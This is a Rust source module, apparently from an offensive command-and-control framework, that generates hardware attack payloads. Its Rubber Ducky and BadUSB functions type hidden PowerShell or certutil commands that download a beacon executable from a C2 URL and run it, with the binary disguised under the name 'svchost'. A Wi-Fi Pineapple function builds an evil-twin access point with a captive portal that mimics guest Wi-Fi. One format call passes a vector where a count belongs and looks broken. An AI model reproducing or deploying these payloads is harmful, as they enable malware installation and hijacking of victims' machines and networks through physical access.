//! Hardware Payload — BadUSB / Rubber Ducky / Wi-Fi Pineapple entegrasyonu.
//!
//! DuckyScript'tan keystroke injection payload'ı üretir, Wi-Fi Pineapple için
//! karma AP ve captive portal yapılandırması hazırlar. Fiziksel erişim
//! sağlandığında otomatik C2 bağlantısı kurulmasını sağlar.
//! Yeni crate yok: pure Rust, dosya sistemi ve string işleme ile çalışır.

use std::fs;
use std::path::Path;
use crate::upk::{self, Value};

/// A parsed DuckyScript command.
pub enum DuckyCmd {
    /// Delay in milliseconds.
    Delay(u32),
    /// Press and release a key or key combination.
    Keys(String),
    /// Type a string.
    String(String),
    /// Repeat the last command N times.
    Repeat(u32),
}

/// Parse a DuckyScript file into commands.
pub fn parse_ducky_script(content: &str) -> Vec<DuckyCmd> {
    let mut cmds = Vec::new();
    for line in content.lines() {
        let line = line.trim();
        if line.is_empty() || line.starts_with("REM") || line.starts_with("//") {
            continue;
        }
        if let Some(rest) = line.strip_prefix("DELAY ") {
            if let Ok(ms) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Delay(ms));
            }
        } else if let Some(rest) = line.strip_prefix("STRING ") {
            cmds.push(DuckyCmd::String(rest.to_string()));
        } else if line == "ENTER" {
            cmds.push(DuckyCmd::Keys("ENTER".to_string()));
        } else if line == "ESC" {
            cmds.push(DuckyCmd::Keys("ESCAPE".to_string()));
        } else if line == "TAB" {
            cmds.push(DuckyCmd::Keys("TAB".to_string()));
        } else if line == "SPACE" {
            cmds.push(DuckyCmd::Keys("SPACE".to_string()));
        } else if line == "CTRL-ALT-DEL" {
            cmds.push(DuckyCmd::Keys("CTRL-ALT-DEL".to_string()));
        } else if let Some(rest) = line.strip_prefix("REPEAT ") {
            if let Ok(n) = rest.parse::<u32>() {
                cmds.push(DuckyCmd::Repeat(n));
            }
        } else {
            // Unknown command: treat as a raw key string.
            cmds.push(DuckyCmd::Keys(line.to_string()));
        }
    }
    cmds
}

/// Render DuckyScript commands as a human-readable keystroke script.
pub fn render_ducky(cmds: &[DuckyCmd]) -> String {
    let mut out = String::new();
    for c in cmds {
        match c {
            DuckyCmd::Delay(ms) => out.push_str(&format!("DELAY {ms}\\n")),
            DuckyCmd::Keys(k) => out.push_str(&format!("KEYS {k}\\n")),
            DuckyCmd::String(s) => out.push_str(&format!("STRING {s}\\n")),
            DuckyCmd::Repeat(n) => out.push_str(&format!("REPEAT {n}\\n")),
        }
    }
    out
}

/// Generate a Rubber Ducky payload that establishes a C2 beacon.
/// The script: opens run dialog, launches powershell, downloads and runs the beacon.
pub fn generate_ducky_beacon(c2_url: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 1000\\n");
    script.push_str("GUI r\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("STRING powershell -WindowStyle Hidden -ExecutionPolicy Bypass -Command \\\"Invoke-WebRequest -Uri ");
    script.push_str(c2_url);
    script.push_str(" -OutFile $env:TEMP\\\\umbra.exe; Start-Process $env:TEMP\\\\umbra.exe\\\"\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("ENTER\\n");
    script.push_str("DELAY 3000\\n");
    script
}

/// Wi-Fi Pineapple karma AP configuration: the AP name the victim auto-connects to.
pub struct PineappleConfig {
    pub ssid: String,
    pub channel: u32,
    pub captive_portal_html: String,
}

/// Generate a Wi-Fi Pineapple karma config that mimics a common open Wi-Fi.
pub fn generate_pineapple_config(ap_name: &str) -> PineappleConfig {
    let captive = format!(
        r#"<!DOCTYPE html>
<html><head><title>Captive Portal - {ap_name}</title></head>
<body>
<h2>Connect to {ap_name}</h2>
<form method="POST" action="/captive">
<label>Accept terms to continue</label><br>
<input type="checkbox" name="agree" required><br><br>
<button type="submit">Connect</button>
</form>
</body></html>"#
    );
    PineappleConfig {
        ssid: ap_name.to_string(),
        channel: 6,
        captive_portal_html: captive,
    }
}

/// Generate a BadUSB payload that drops the beacon binary via certutil.
pub fn generate_badusb_payload(c2_url: &str, beacon_name: &str) -> String {
    let mut script = String::new();
    script.push_str("DELAY 2000\\n");
    script.push_str("GUI r\\n");
    script.push_str("DELAY 500\\n");
    script.push_str("STRING cmd\\n");
    script.push_str("DELAY 300\\n");
    script.push_str("CTRL-SHIFT ENTER\\n");
    script.push_str("DELAY 1000\\n");
    script.push_str("STRING certutil -urlcache -split -f ");
    script.push_str(c2_url);
    script.push_str(" C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\\n");
    script.push_str("DELAY 1000\\n");
    script.push_str("STRING C:\\\\Windows\\\\Temp\\\\");
    script.push_str(beacon_name);
    script.push_str(".exe\\n");
    script.push_str("DELAY 300\\n");
    script.push_str("ENTER\\n");
    script.push_str("DELAY 5000\\n");
    script
}

/// Task entry point: `hardware.ducky` — generate a DuckyScript payload.
pub fn hardware_ducky(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let payload = args.str_or("payload", "beacon");
    let script = if payload == "badusb" {
        generate_badusb_payload(c2_url, "update")
    } else {
        generate_ducky_beacon(c2_url)
    };
    let cmds = parse_ducky_script(&script);
    let rendered = render_ducky(&cmds);
    Ok((
        format!("DuckyScript payload ({cmds} commands):\\n{rendered}"),
        vec![("command_count", upk::u(cmds.len() as u64)), ("payload", upk::s(payload))],
    ))
}

/// Task entry point: `hardware.wifipineapple` — generate Pineapple karma config.
pub fn hardware_wifipineapple(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let ap_name = args.str_or("ap_name", "Free_WiFi");
    let cfg = generate_pineapple_config(ap_name);
    Ok((
        format!(
            "Wi-Fi Pineapple karma config:\\nSSID: {}\\nChannel: {}\\nCaptive portal: {} bytes\\n{}",
            cfg.ssid, cfg.channel, cfg.captive_portal_html.len(), cfg.captive_portal_html
        ),
        vec![("ssid", upk::s(&cfg.ssid)), ("channel", upk::u(cfg.channel))],
    ))
}

/// Task entry point: `hardware.generate` — generate a hardware payload file.
pub fn hardware_generate(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let kind = args.str_or("kind", "ducky");
    let c2_url = args.str_or("c2_url", "http://127.0.0.1:8080/beacon");
    let out = match kind {
        "ducky" => generate_ducky_beacon(c2_url),
        "badusb" => generate_badusb_payload(c2_url, "svchost"),
        "pineapple" => {
            let cfg = generate_pineapple_config("Corporate_Guest");
            cfg.captive_portal_html
        }
        _ => return Err(format!("unknown hardware kind: {kind}")),
    };
    Ok((out, vec![("kind", upk::s(kind))]))
}
